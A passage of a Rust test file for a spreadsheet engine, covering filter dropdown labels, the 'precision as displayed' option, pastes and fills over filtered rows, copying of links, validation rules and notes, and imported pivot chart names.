    // A2 is blank (an empty text) shown `1234` by its text section; A3 holds 1234 shown `1.234`.
    let s = filtered(json!([["n"], ["-"], [1234], ["x"]]), &[("A2", "=\"\"")], &[("A2", "0;0;0;\"1234\""), ("A3", "#,##0")], &["1234"]);
    assert_eq!((text(&s, "A2"), text(&s, "A3")), ("1234".into(), "1.234".into()));
    assert_eq!(hidden(&s), vec![1, 3]);
    // No cell shows `1.234` but A2 holds it: its row stays, and its dropdown entry is checked.
    let s = filtered(json!([["n"], [1.234], ["x"]]), &[], &[], &["1.234"]);
    assert_eq!(text(&s, "A2"), "1,234");
    assert_eq!(hidden(&s), vec![2]);
    assert_eq!(crate::cmd::data::filter_values(&s.doc().unwrap().wb, 0, 0), vec![("1,234".to_string(), true), ("x".to_string(), false)]);
    // Under Unicode case folding, `ä1` is a displayed label for `Ä1` and blocks A3's canonical value.
    let s = filtered(json!([["t"], ["ä1"], ["Ä1"], ["x"]]), &[], &[("A3", "\"prefix\"@")], &["Ä1"]);
    assert_eq!(text(&s, "A3"), "prefixÄ1");
    assert_eq!(hidden(&s), vec![2, 3]);
    let choices = crate::cmd::data::filter_values(&s.doc().unwrap().wb, 0, 0);
    assert!(choices.contains(&("ä1".to_string(), true)));
    assert!(choices.contains(&("prefixÄ1".to_string(), false)));
}

/// The dropdown lists at most a million rows, but a label below them still decides its checkbox.
#[test]
fn a_label_past_the_dropdown_cap_still_blocks_the_canonical_spelling() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["n"], [1234]]})).unwrap();
    s.execute("home.numberFormat", json!({"range": "A2", "code": "#,##0"})).unwrap();
    s.execute("cell.set", json!({"cell": "A1000003", "input": "'1234"})).unwrap();
    s.execute("data.filter", json!({"range": "A1:A1000003"})).unwrap();
    s.execute("data.filterBy", json!({"column": "A", "values": ["1234"]})).unwrap();
    let wb = &s.doc().unwrap().wb;
    assert!(wb.sheet(0).unwrap().is_row_hidden(1), "A2 shows 1,234 and `1234` is A1000003's label");
    assert!(crate::cmd::data::filter_values(wb, 0, 0).contains(&("1,234".to_string(), false)));
}

/// The clipboard's text is read back by `edit.paste`, which reads en-US: a number copied from a
/// region pastes back as the same number, not as the region's grouped text read the en-US way.
#[test]
fn copied_numbers_paste_back_as_the_same_numbers_in_a_region() {
    let mut s = s();
    std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb).region = gridcraft_core::region::find("de-DE").unwrap();
    s.execute("range.setValues", json!({"range": "A1", "values": [[1234.5]]})).unwrap();
    s.execute("home.numberFormat", json!({"range": "A1", "code": "#,##0.00"})).unwrap();
    assert_eq!(crate::display::cell_text(&s.doc().unwrap().wb, s.doc().unwrap().wb.active().unwrap(), CellRef::parse("A1").unwrap()), "1.234,50");
    let text = s.execute("edit.copy", json!({"range": "A1"})).unwrap()["text"].as_str().unwrap().to_string();
    // Another session has no internal clipboard, so the paste goes through the text.
    let mut other = self::s();
    other.execute("edit.paste", json!({"text": text, "at": "B2"})).unwrap();
    assert_eq!(v(&other, "B2").as_f64(), Some(1234.5), "{text:?}");
}

/// "Set precision as displayed" (formulas.calculationOptions `precisionAsDisplayed`). Behaviour
/// observed in Excel through COM with synthetic values: turning it on rounds existing constants
/// and formulas to their formats; constants typed or reformatted while it is on are rounded at
/// once (permanently: a wider format later doesn't bring digits back); General keeps full
/// precision; turning it off restores formulas on recalculation, not constants.
#[test]
fn precision_as_displayed_option() {
    let mut s = s();
    let num = |s: &Session, a: &str| v(s, a).as_f64().unwrap_or(f64::NAN);
    s.execute("cell.set", json!({"cell": "A1", "input": "1.23456"})).unwrap();
    s.execute("cell.set", json!({"cell": "A2", "input": "=A1*100"})).unwrap();
    s.execute("cell.set", json!({"cell": "A3", "input": "=7/3"})).unwrap();
    s.execute("cell.set", json!({"cell": "A4", "input": "0.333333333333333"})).unwrap();
    s.execute("home.numberFormat", json!({"range": "A1", "code": "0.00"})).unwrap();
    s.execute("home.numberFormat", json!({"range": "A3", "code": "0"})).unwrap();
    assert_eq!((num(&s, "A1"), num(&s, "A3")), (1.23456, 7.0 / 3.0));
    let r = s.execute("formulas.calculationOptions", json!({"precisionAsDisplayed": true})).unwrap();
    assert_eq!(r["precisionAsDisplayed"], true);
    assert_eq!((num(&s, "A1"), num(&s, "A2"), num(&s, "A3"), num(&s, "A4")), (1.23, 123.0, 2.0, 0.333333333333333));
    let r = s.execute("file.options", json!({})).unwrap();
    assert_eq!(r["calculation"]["precisionAsDisplayed"], true);
    // Typed while on: rounded to the cell's format, and dependents read the rounded value.
    s.execute("cell.set", json!({"cell": "A1", "input": "4.56789"})).unwrap();
    assert_eq!((num(&s, "A1"), num(&s, "A2")), (4.57, 457.0));
    s.execute("range.setValues", json!({"range": "A1", "values": [[5.43219]]})).unwrap();
    assert_eq!(num(&s, "A1"), 5.43);
    // Reformatting while on rounds a constant and a formula at once.
    s.execute("cell.set", json!({"cell": "B1", "input": "1.23456"})).unwrap();
    s.execute("cell.set", json!({"cell": "B2", "input": "=1.23456"})).unwrap();
    s.execute("cell.set", json!({"cell": "B3", "input": "=B1*100"})).unwrap();
    assert_eq!(num(&s, "B1"), 1.23456);
    s.execute("home.numberFormat", json!({"range": "B1:B2", "code": "0.0"})).unwrap();
    assert_eq!((num(&s, "B1"), num(&s, "B2"), num(&s, "B3")), (1.2, 1.2, 120.0));
    // The constant's digits are gone for good; the formula is rounded again from its result.
    s.execute("home.numberFormat", json!({"range": "B1:B2", "code": "0.0000"})).unwrap();
    assert_eq!((num(&s, "B1"), num(&s, "B2")), (1.2, 1.2346));
    // Undo brings the unrounded constant back.
    s.execute("edit.undo", json!({})).unwrap();
    s.execute("edit.undo", json!({})).unwrap();
    assert_eq!(num(&s, "B1"), 1.23456);
    // Saved with the workbook, and applied on recalculation after reopening.
    reopen(&mut s);
    assert!(s.doc().unwrap().wb.calc.precision_as_displayed);
    assert_eq!(num(&s, "A3"), 2.0);
    // Off: formulas get their full precision back, constants stay rounded.
    s.execute("formulas.calculationOptions", json!({"precisionAsDisplayed": false})).unwrap();
    assert_eq!((num(&s, "A1"), num(&s, "A3")), (5.43, 7.0 / 3.0));
}

/// Reformatting a cell a dynamic array spills into rounds that element as displayed: the cell
/// holds no stored value (the spill lives in `Sheet::spill`), so the edit changes only its
/// style, and the anchor must be recalculated for the element to be rounded.
#[test]
fn precision_as_displayed_rounds_a_reformatted_spill_cell() {
    let mut s = s();
    let num = |s: &Session, a: &str| v(s, a).as_f64().unwrap_or(f64::NAN);
    s.execute("cell.set", json!({"cell": "F1", "input": "=SEQUENCE(3,1,0.123,0.111)"})).unwrap();
    s.execute("formulas.calculationOptions", json!({"precisionAsDisplayed": true})).unwrap();
    s.execute("cell.set", json!({"cell": "G1", "input": "=SUM(F1:F3)"})).unwrap();
    let (f2, f3) = (0.123 + 0.111, 0.123 + 0.111 * 2.0);
    assert_eq!((num(&s, "F1"), num(&s, "F2"), num(&s, "F3")), (0.123, f2, f3));
    // Formatting a spill destination (the anchor is not in the edit) rounds just that element.
    s.execute("home.numberFormat", json!({"range": "F2", "code": "0.0"})).unwrap();
    assert_eq!((num(&s, "F1"), num(&s, "F2"), num(&s, "F3")), (0.123, 0.2, f3));
    assert_eq!(num(&s, "G1"), 0.123 + 0.2 + f3);
    // A range covering anchor and spill, and a whole column, round every element.
    s.execute("home.numberFormat", json!({"range": "F:F", "code": "0.00"})).unwrap();
    assert_eq!((num(&s, "F1"), num(&s, "F2"), num(&s, "F3")), (0.12, 0.23, 0.35));
    assert_eq!(num(&s, "G1"), 0.12 + 0.23 + 0.35);
    // Formatting a cell that no spill covers changes nothing.
    s.execute("home.numberFormat", json!({"range": "F4", "code": "0.0"})).unwrap();
    assert_eq!(num(&s, "F3"), 0.35);
}
#[test]
fn precision_as_displayed_enable_undoes_in_one_step() {
    let mut s = s();
    let num = |s: &Session, a: &str| v(s, a).as_f64().unwrap_or(f64::NAN);
    s.execute("cell.set", json!({"cell": "A1", "input": "1.23456"})).unwrap();
    s.execute("cell.set", json!({"cell": "A2", "input": "=A1*100"})).unwrap();
    s.execute("home.numberFormat", json!({"range": "A1", "code": "0.00"})).unwrap();
    s.execute("formulas.calculationOptions", json!({"precisionAsDisplayed": true})).unwrap();
    assert_eq!((num(&s, "A1"), num(&s, "A2")), (1.23, 123.0));
    // One undo brings back the constants and the flag together.
    s.execute("edit.undo", json!({})).unwrap();
    assert!(!s.doc().unwrap().wb.calc.precision_as_displayed);
    assert_eq!((num(&s, "A1"), num(&s, "A2")), (1.23456, 1.23456 * 100.0));
}

#[test]
fn precision_as_displayed_applies_in_manual_mode() {
    let mut s = s();
    let num = |s: &Session, a: &str| v(s, a).as_f64().unwrap_or(f64::NAN);
    s.execute("cell.set", json!({"cell": "A1", "input": "1.23456"})).unwrap();
    s.execute("cell.set", json!({"cell": "A2", "input": "=A1*100"})).unwrap();
    s.execute("home.numberFormat", json!({"range": "A1", "code": "0.00"})).unwrap();
    s.execute("formulas.calculationOptions", json!({"mode": "manual"})).unwrap();
    // Turning it on rounds the values at once, without a calculation.
    s.execute("formulas.calculationOptions", json!({"precisionAsDisplayed": true})).unwrap();
    assert_eq!((num(&s, "A1"), num(&s, "A2")), (1.23, 123.0));
    // Turning it off recalculates at once too: the formula reads the rounded constant.
    s.execute("formulas.calculationOptions", json!({"precisionAsDisplayed": false})).unwrap();
    assert_eq!((num(&s, "A1"), num(&s, "A2")), (1.23, 1.23 * 100.0));
}

#[test]
fn precision_as_displayed_on_a_protected_sheet_keeps_locked_constants() {
    let mut s = s();
    let num = |s: &Session, a: &str| v(s, a).as_f64().unwrap_or(f64::NAN);
    s.execute("cell.set", json!({"cell": "A1", "input": "1.23456"})).unwrap();
    s.execute("cell.set", json!({"cell": "A2", "input": "=A1*100"})).unwrap();
    s.execute("cell.set", json!({"cell": "B1", "input": "1.23456"})).unwrap();
    s.execute("home.numberFormat", json!({"range": "A1:B1", "code": "0.00"})).unwrap();
    s.execute("home.lockCell", json!({"range": "B1", "on": false})).unwrap();
    s.execute("review.protectSheet", json!({})).unwrap();
    // Turning the option on is not refused: the locked constant keeps its digits, the unlocked
    // one is rounded.
    s.execute("formulas.calculationOptions", json!({"precisionAsDisplayed": true})).unwrap();
    assert!(s.doc().unwrap().wb.calc.precision_as_displayed);
    assert_eq!((num(&s, "A1"), num(&s, "B1"), num(&s, "A2")), (1.23456, 1.23, 1.23456 * 100.0));
    // Reformatting a locked constant, on a sheet that allows formatting, keeps its digits too.
    s.execute("review.unprotectSheet", json!({})).unwrap();
    s.execute("review.protectSheet", json!({"formatCells": true})).unwrap();
    s.execute("home.numberFormat", json!({"range": "A1", "code": "0.0"})).unwrap();
    assert_eq!(num(&s, "A1"), 1.23456);
}

#[test]
fn precision_as_displayed_rounds_a_legacy_array_by_each_cell() {
    let mut s = s();
    let num = |s: &Session, a: &str| v(s, a).as_f64().unwrap_or(f64::NAN);
    s.execute("range.setValues", json!({"range": "A1", "values": [[1], [2]]})).unwrap();
    s.execute("home.numberFormat", json!({"range": "B1", "code": "0.00"})).unwrap();
    s.execute("home.numberFormat", json!({"range": "B2", "code": "0.0"})).unwrap();
    s.execute("selection.set", json!({"range": "B1:B2"})).unwrap();
    s.execute("cell.set", json!({"input": "=A1:A2/3", "array": true})).unwrap();
    assert_eq!((num(&s, "B1"), num(&s, "B2")), (1.0 / 3.0, 2.0 / 3.0));
    // Each element takes the format of the cell it lands in.
    s.execute("formulas.calculationOptions", json!({"precisionAsDisplayed": true})).unwrap();
    assert_eq!((num(&s, "B1"), num(&s, "B2")), (0.33, 0.7));
}

#[test]
fn precision_as_displayed_rounds_numbers_written_to_a_new_sheet() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [[1], [2], [4], [7], [3], [5]]})).unwrap();
    // Histogram output on a new sheet, with the option off, keeps full precision.
    s.execute("data.analysisToolPak", json!({"tool": "histogram", "range": "Sheet1!A1:A6", "cumulative": true, "newSheet": "Raw"})).unwrap();
    let raw: Vec<(CellRef, f64)> = {
        let d = s.doc().unwrap();
        let sh = d.wb.sheet(d.wb.sheet_index("Raw").unwrap()).unwrap();
        sh.cells
            .iter()
            .filter_map(|(c, cell)| match cell.value {
                Value::Number(n) if cell.formula.is_none() => Some((c, n)),
                _ => None,
            })
            .collect()
    };
    s.execute("formulas.calculationOptions", json!({"precisionAsDisplayed": true})).unwrap();
    s.execute("data.analysisToolPak", json!({"tool": "histogram", "range": "Sheet1!A1:A6", "cumulative": true, "newSheet": "Rounded"})).unwrap();
    let d = s.doc().unwrap();
    let si = d.wb.sheet_index("Rounded").unwrap();
    let sh = d.wb.sheet(si).unwrap();
    let mut prec = gridcraft_calc::DisplayedPrecision::new();
    let mut rounded = 0;
    for (c, n) in &raw {
        let want = prec.round(&d.wb, si, *c, *n);
        assert_eq!(sh.value(*c), Value::Number(want), "{c:?}");
        rounded += usize::from(want != *n);
    }
    // Cumulative shares of six values are sixths, which the percent format rounds.
    assert!(rounded > 0, "the histogram's formatted cells should be rounded");
}

/// #1101: repeating one cell or row down a filtered selection (paste, Ctrl+Enter, Fill Down) skips
/// the rows the filter hides, as in Excel. A taller pasted block goes straight down, and rows
/// hidden by hand are written, also as in Excel (each case measured in Excel for Microsoft 365).
#[test]
fn fills_and_single_row_pastes_skip_filtered_rows() {
    let fresh = s;
    let filtered = || {
        let mut s = fresh();
        let mut rows = vec![json!(["Val", "Tag"])];
        for i in 2..=11 {
            rows.push(json!([format!("v{i}"), if [3, 5, 7, 9].contains(&i) { "hide" } else { "keep" }]));
        }
        s.execute("range.setValues", json!({"range": "A1", "values": rows})).unwrap();
        s.execute("range.setValues", json!({"range": "E1", "values": [["X", "W"], ["Y", ""]]})).unwrap();
        s.execute("selection.set", json!({"range": "A1:B1"})).unwrap();
        s.execute("data.filter", json!({})).unwrap();
        assert_eq!(s.execute("data.filterBy", json!({"column": "B", "values": ["keep"]})).unwrap()["hiddenRows"], 4);
        s
    };
    let col = |s: &Session, c: &str| -> Vec<Value> { (2..=11).map(|r| v(s, &format!("{c}{r}"))).collect() };
    let skipped =
        |x: &str| -> Vec<Value> { (2..=11).map(|r| Value::from(if [3, 5, 7, 9].contains(&r) { format!("v{r}") } else { x.to_string() })).collect() };

    // One cell pasted over the filtered rows.
    let mut s = filtered();
    s.execute("edit.copy", json!({"range": "E1"})).unwrap();
    s.execute("selection.set", json!({"range": "A2:A11"})).unwrap();
    s.execute("edit.paste", json!({})).unwrap();
    assert_eq!(col(&s, "A"), skipped("X"));

    // One row (two cells) pasted over the filtered rows.
    let mut s = filtered();
    s.execute("edit.copy", json!({"range": "E1:F1"})).unwrap();
    s.execute("selection.set", json!({"range": "A2:B11"})).unwrap();
    s.execute("edit.paste", json!({})).unwrap();
    assert_eq!(col(&s, "A"), skipped("X"));
    assert_eq!(v(&s, "B3"), Value::from("hide"));
    assert_eq!(v(&s, "B4"), Value::from("W"));

    // A two-row block is pasted straight down, hidden rows included.
    let mut s = filtered();
    s.execute("edit.copy", json!({"range": "E1:E2"})).unwrap();
    s.execute("selection.set", json!({"range": "A2:A11"})).unwrap();
    s.execute("edit.paste", json!({})).unwrap();
    assert_eq!(col(&s, "A"), ["X", "Y", "X", "Y", "X", "Y", "X", "Y", "X", "Y"].map(Value::from));

    // Ctrl+Enter.
    let mut s = filtered();
    s.execute("selection.set", json!({"range": "A2:A11"})).unwrap();
    s.execute("range.fill", json!({"input": "Z"})).unwrap();
    assert_eq!(col(&s, "A"), skipped("Z"));

    // Fill Down, and a formula filled down still adjusts to the row it lands in.
    let mut s = filtered();
    s.execute("edit.fillDown", json!({"range": "A2:A11"})).unwrap();
    assert_eq!(col(&s, "A"), skipped("v2"));
    s.execute("cell.set", json!({"cell": "C2", "input": "=ROW()"})).unwrap();
    s.execute("edit.fillDown", json!({"range": "C2:C11"})).unwrap();
    assert_eq!(v(&s, "C4"), Value::Number(4.0));
    assert!(v(&s, "C3").is_empty());

    // Fill Up and Fill Right skip them too.
    let mut s = filtered();
    s.execute("edit.fillUp", json!({"range": "A2:A11"})).unwrap();
    assert_eq!(col(&s, "A"), skipped("v11"));
    let mut s = filtered();
    s.execute("range.setValues", json!({"range": "C2", "values": [["c2"], ["c3"], ["c4"]]})).unwrap();
    s.execute("edit.fillRight", json!({"range": "A2:C4"})).unwrap();
    assert_eq!([v(&s, "C2"), v(&s, "C3"), v(&s, "C4")], [Value::from("v2"), Value::from("c3"), Value::from("v4")]);
    s.execute("edit.undo", json!({})).unwrap();
    assert_eq!(v(&s, "C4"), Value::from("c4"));

    // Copying the filtered range takes only the rows showing, formulas as their values; a cut
    // still moves every row.
    let mut s = filtered();
    s.execute("cell.set", json!({"cell": "C2", "input": "=ROW()"})).unwrap();
    s.execute("edit.fillDown", json!({"range": "C2:C11"})).unwrap();
    let r = s.execute("edit.copy", json!({"range": "A1:C11"})).unwrap();
    assert_eq!(
        r["text"],
        "Val	Tag	
v2	keep	2
v4	keep	4
v6	keep	6
v8	keep	8
v10	keep	10
v11	keep	11
"
    );
    s.execute("edit.paste", json!({"at": "H20"})).unwrap();
    let pasted: Vec<Value> = (20..=27).map(|r| v(&s, &format!("H{r}"))).collect();
    assert_eq!(pasted, ["Val", "v2", "v4", "v6", "v8", "v10", "v11"].map(Value::from).into_iter().chain([Value::Empty]).collect::<Vec<_>>());
    assert_eq!(v(&s, "J22"), Value::Number(4.0));
    assert!(s.doc().unwrap().wb.active().unwrap().cell(CellRef::parse("J22").unwrap()).unwrap().formula.is_none());
    let mut s = filtered();
    s.execute("edit.cut", json!({"range": "A1:B11"})).unwrap();
    s.execute("edit.paste", json!({"at": "H20"})).unwrap();
    assert_eq!(v(&s, "H22"), Value::from("v3"));

    // Rows hidden by hand (no filter) are written, as in Excel.
    let mut s = fresh();
    s.execute("range.setValues", json!({"range": "A1", "values": [["a"], ["b"], ["c"]]})).unwrap();
    s.execute("home.hideRows", json!({"rows": "2:2"})).unwrap();
    s.execute("selection.set", json!({"range": "A1:A3"})).unwrap();
    s.execute("range.fill", json!({"input": "Z"})).unwrap();
    assert_eq!(v(&s, "A2"), Value::from("Z"));
}

/// A table of ten rows (A1:B11) with a link on every value cell, four of its rows hidden by a
/// filter (3, 5, 7, 9), and a spare corner at E1 to copy from.
fn filtered_rows_with_links() -> Session {
    let mut s = s();
    let mut rows = vec![json!(["Val", "Tag"])];
    for i in 2..=11 {
        rows.push(json!([format!("v{i}"), if [3, 5, 7, 9].contains(&i) { "hide" } else { "keep" }]));
    }
    s.execute("range.setValues", json!({"range": "A1", "values": rows})).unwrap();
    s.execute("range.setValues", json!({"range": "E1", "values": [["X"]]})).unwrap();
    let sh = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb).sheet_mut(0).unwrap();
    for r in 2..=11u32 {
        sh.hyperlinks.insert(
            CellRef::new(r - 1, 0),
            gridcraft_model::Hyperlink { target: format!("https://example.com/{r}"), tooltip: None, external: true, auto_pasted: false },
        );
    }
    s.execute("selection.set", json!({"range": "A1:B1"})).unwrap();
    s.execute("data.filter", json!({})).unwrap();
    s.execute("data.filterBy", json!({"column": "B", "values": ["keep"]})).unwrap();
    s
}

fn cell_link_target(s: &Session, cell: &str) -> Option<String> {
    s.doc().unwrap().wb.active().unwrap().hyperlinks.get(&CellRef::parse(cell).unwrap()).map(|h| h.target.clone())
}

fn cell_validation(s: &Session, cell: &str) -> Option<String> {
    let c = CellRef::parse(cell).unwrap();
    s.doc().unwrap().wb.active().unwrap().validations.iter().find(|d| d.ranges.iter().any(|r| r.contains(c))).map(|d| d.f1.clone())
}

/// Copying a filtered range packs the rows showing into one block; their links and validation
/// rules travel with them, and those of the hidden rows are left behind.
#[test]
fn filtered_copy_pastes_links_and_validation_of_the_rows_showing_only() {
    let mut s = filtered_rows_with_links();
    for (cell, source) in [("A3", "\"hidden\""), ("A4", "\"showing\""), ("A9", "\"hidden too\"")] {
        s.execute("data.validation", json!({"range": cell, "type": "list", "formula1": source})).unwrap();
    }
    s.execute("edit.copy", json!({"range": "A1:B11"})).unwrap();
    s.execute("edit.paste", json!({"at": "H20"})).unwrap();
    let links: Vec<Option<String>> = (20..=26).map(|r| cell_link_target(&s, &format!("H{r}"))).collect();
    let expected: Vec<Option<String>> =
        [None, Some(2u32), Some(4), Some(6), Some(8), Some(10), Some(11)].iter().map(|n| n.map(|n| format!("https://example.com/{n}"))).collect();
    assert_eq!(links, expected);
    let rules: Vec<Option<String>> = (20..=26).map(|r| cell_validation(&s, &format!("H{r}"))).collect();
    assert_eq!(rules, [None, None, Some("\"showing\"".to_string()), None, None, None, None]);
    // The source keeps its own links and rules where they were.
    assert_eq!(cell_link_target(&s, "A3").as_deref(), Some("https://example.com/3"));
    assert_eq!(cell_validation(&s, "A3").as_deref(), Some("\"hidden\""));
}

/// One cell pasted over a filtered column leaves the rules of the rows the filter hides alone, and
/// does not give them the copied rule, with or without Skip Blanks.
#[test]
fn single_row_paste_over_filtered_rows_leaves_their_validation_alone() {
    for skip_blanks in [false, true] {
        let mut s = filtered_rows_with_links();
        s.execute("data.validation", json!({"range": "E1", "type": "list", "formula1": "\"copied\""})).unwrap();
        s.execute("data.validation", json!({"range": "A2:A5", "type": "list", "formula1": "\"old\""})).unwrap();
        s.execute("edit.copy", json!({"range": "E1"})).unwrap();
        s.execute("selection.set", json!({"range": "A2:A11"})).unwrap();
        s.execute("edit.pasteSpecial", json!({"what": "all", "skipBlanks": skip_blanks})).unwrap();
        let rules: Vec<Option<String>> = (2..=11).map(|r| cell_validation(&s, &format!("A{r}"))).collect();
        let showing = Some("\"copied\"".to_string());
        let old = Some("\"old\"".to_string());
        assert_eq!(
            rules,
            [showing.clone(), old.clone(), showing.clone(), old, showing.clone(), None, showing.clone(), None, showing.clone(), showing],
            "skip blanks: {skip_blanks}"
        );
    }
}

/// Insert Copied Cells after a filtered copy of whole rows makes room for the rows copied, not for
/// the rows that were selected.
#[test]
fn insert_copied_cells_after_a_filtered_row_copy_inserts_only_the_rows_showing() {
    let mut s = filtered_rows_with_links();
    s.execute("cell.set", json!({"cell": "A30", "input": "below"})).unwrap();
    s.execute("edit.copy", json!({"range": "1:11"})).unwrap();
    s.execute("selection.set", json!({"range": "A20"})).unwrap();
    s.execute("home.insertCopiedCells", json!({})).unwrap();
    // Seven rows were copied (the header and six rows showing).
    assert_eq!(v(&s, "A37"), Value::from("below"));
    assert_eq!(v(&s, "A20"), Value::from("Val"));
    assert_eq!(v(&s, "A26"), Value::from("v11"));
    assert_eq!(v(&s, "A27"), Value::Empty);
}

/// Copying a filtered range with many separate runs of rows showing moves each row's note, link and
/// merge with it, and leaves the hidden rows' behind.
#[test]
fn filtered_copy_with_many_runs_moves_notes_and_merges_with_their_rows() {
    let mut s = s();
    let mut rows = vec![json!(["Val", "Tag"])];
    for i in 2..=2001 {
        rows.push(json!([format!("v{i}"), if i % 2 == 1 { "hide" } else { "keep" }]));
    }
    s.execute("range.setValues", json!({"range": "A1", "values": rows})).unwrap();
    let sh = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb).sheet_mut(0).unwrap();
    for r in 2..=2001u32 {
        let note = gridcraft_model::Comment {
            uid: Default::default(),
            author: "a".into(),
            text: format!("note {r}"),
            replies: vec![],
            other_threads: vec![],
            threaded: false,
            resolved: false,
            visible: false,
            dates: vec![],
            note_box: None,
            preserved_note_text: None,
        };
        sh.comments.insert(CellRef::new(r - 1, 0), note);
    }
    sh.merges.push(gridcraft_core::RangeRef::new(CellRef::new(3, 1), CellRef::new(3, 2)));
    sh.merges.push(gridcraft_core::RangeRef::new(CellRef::new(2, 1), CellRef::new(2, 2)));
    s.execute("selection.set", json!({"range": "A1:B1"})).unwrap();
    s.execute("data.filter", json!({})).unwrap();
    s.execute("data.filterBy", json!({"column": "B", "values": ["keep"]})).unwrap();
    s.execute("edit.copy", json!({"range": "A1:C2001"})).unwrap();
    s.execute("edit.paste", json!({"at": "H1"})).unwrap();
    let sh = s.doc().unwrap().wb.active().unwrap();
    let note = |row: u32| sh.comments.get(&CellRef::new(row - 1, 7)).map(|c| c.text.clone());
    assert_eq!(note(1), None);
    assert_eq!(note(2).as_deref(), Some("note 2"));
    assert_eq!(note(3).as_deref(), Some("note 4"));
    assert_eq!(note(1001).as_deref(), Some("note 2000"));
    assert_eq!(sh.comments.keys().filter(|c| c.col == 7).count(), 1000);
    // Only the merge on a row showing (row 4) came along, packed to the row it landed in (row 3).
    assert!(sh.merges.contains(&gridcraft_core::RangeRef::new(CellRef::new(2, 8), CellRef::new(2, 9))));
    assert_eq!(sh.merges.iter().filter(|m| m.start.col >= 7).count(), 1);
}

fn session_with_formatted_legacy_note() -> Session {
    let mut s = s();
    let at = CellRef::new(0, 0);
    s.execute("review.newNote", json!({"cell": "A1", "author": "A", "text": "Original"})).unwrap();
    let sheet = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb).sheet_mut(0).unwrap();
    sheet.comments.get_mut(&at).unwrap().preserved_note_text = Some(std::sync::Arc::new(gridcraft_model::preserved::PreservedNoteText {
        author: "A".into(),
        text: "Original".into(),
        xml: "<text><r><rPr><b/></rPr><t>Original</t></r></text>".into(),
    }));
    s
}

#[test]
fn editing_a_note_back_to_its_original_text_does_not_restore_imported_formatting() {
    let mut s = session_with_formatted_legacy_note();
    let at = CellRef::new(0, 0);
    for text in ["Edited", "Original"] {
        s.execute("review.newNote", json!({"cell": "A1", "text": text})).unwrap();
    }
    let note = &s.doc().unwrap().wb.active().unwrap().comments[&at];
    assert_eq!(note.text, "Original");
    assert!(note.preserved_note_text.is_none());
}

#[test]
fn replying_to_a_note_or_converting_it_releases_imported_formatting_until_undo() {
    let at = CellRef::new(0, 0);
    for (command, params, threaded, reply_count) in
        [("review.replyComment", json!({"cell": "A1", "text": "Reply"}), false, 1), ("review.convertToComments", json!({}), true, 0)]
    {
        let mut s = session_with_formatted_legacy_note();
        s.execute(command, params).unwrap();

        let note = &s.doc().unwrap().wb.active().unwrap().comments[&at];
        assert_eq!(note.text, "Original");
        assert_eq!(note.threaded, threaded, "{command}");
        assert_eq!(note.replies.len(), reply_count, "{command}");
        assert!(note.preserved_note_text.is_none(), "{command}");

        s.execute("edit.undo", json!({})).unwrap();
        let note = &s.doc().unwrap().wb.active().unwrap().comments[&at];
        assert!(!note.threaded);
        assert!(note.replies.is_empty());
        assert!(note.preserved_note_text.as_ref().unwrap().xml.contains("<b/>"));
    }
}

#[test]
fn imported_pivot_chart_names_follow_edits_after_a_save() {
    use std::io::{Cursor, Read, Write};

    use gridcraft_model::DefinedName;

    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [[null, "Sales"], ["a", 1], ["b", 2]]})).unwrap();
    s.execute("insert.chart", json!({"range": "A1:B3", "type": "column"})).unwrap();
    let wb = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb);
    let chart = &mut wb.sheet_mut(0).unwrap().charts[0];
    chart.pivot = Some("Sheet1!PivotTable1".into());
    let series = &chart.series[0];
    let refs = [(series.name.clone().unwrap(), "Title"), (series.categories.clone().unwrap(), "Labels"), (series.values.clone(), "MyValues")];
    let mut literal = series.clone();
    literal.name = Some("\"(Title)\"".into());
    chart.series.push(literal);
    for (formula, name) in &refs {
        wb.names_mut().push(DefinedName { name: (*name).into(), scope: None, formula: formula.clone(), comment: String::new(), hidden: false });
    }
    // A sheet-local name must not hide an explicitly workbook-scoped reference.
    wb.names_mut().push(DefinedName { name: "Title".into(), scope: Some(0), formula: "$A$2".into(), comment: String::new(), hidden: false });
    // Original fixture: write our own cell-reference caches, then change just c:f to names.
    // This keeps the import witness independent of named-cache emission on save. A title
    // name wrapped in parentheses must stay live while it is plotted and saved too.
    let bytes = gridcraft_xlsx::write_xlsx(wb).unwrap();
    let mut input = zip::ZipArchive::new(Cursor::new(bytes)).unwrap();
    let mut output = zip::ZipWriter::new(Cursor::new(Vec::new()));
    for i in 0..input.len() {
        let mut part = input.by_index(i).unwrap();
        if part.name().unwrap() == "xl/charts/chart1.xml" {
            let mut xml = String::new();
            part.read_to_string(&mut xml).unwrap();
            for (formula, name) in &refs {
                let from = format!("<c:f>{formula}</c:f>");
                assert!(xml.contains(&from));
                let to = if *name == "Title" { format!("<c:f>([0]!{name})</c:f>") } else { format!("<c:f>[0]!{name}</c:f>") };
                xml = xml.replace(&from, &to);
            }
            output.start_file(part.name().unwrap(), zip::write::SimpleFileOptions::default()).unwrap();
            output.write_all(xml.as_bytes()).unwrap();
        } else {
            output.raw_copy_file(part).unwrap();
        }
    }
    let bytes = output.finish().unwrap().into_inner();
    s.execute("file.open", json!({"name": "named-pivot.xlsx", "base64": crate::io::base64_encode(&bytes)})).unwrap();
    let resolved = |s: &Session| {
        let wb = &s.doc().unwrap().wb;
        gridcraft_chart::resolve(wb, 0, &wb.sheet(0).unwrap().charts[0])
    };
    let before = resolved(&s);
    assert_eq!(before.series[1].name, "(Title)");
    s.execute("range.setValues", json!({"range": "A1", "values": [[null, "Updated"], ["changed", 7]]})).unwrap();
    let after = resolved(&s);
    assert_ne!(after.series[0].values, before.series[0].values);
    assert_ne!(after.categories, before.categories);
    assert_ne!(after.series[0].name, before.series[0].name);
    assert_eq!(after.series[1].name, before.series[1].name, "the explicitly literal title stays literal");
    let saved = gridcraft_xlsx::write_xlsx(&s.doc().unwrap().wb).unwrap();
    s.execute("file.open", json!({"name": "saved-pivot.xlsx", "base64": crate::io::base64_encode(&saved)})).unwrap();
    assert_eq!(resolved(&s), after);
    // Reopen the original import so the rename check explicitly starts with its
    // parenthesized title, independently of whether a save preserves or regenerates XML.
    s.execute("file.open", json!({"name": "named-pivot.xlsx", "base64": crate::io::base64_encode(&bytes)})).unwrap();
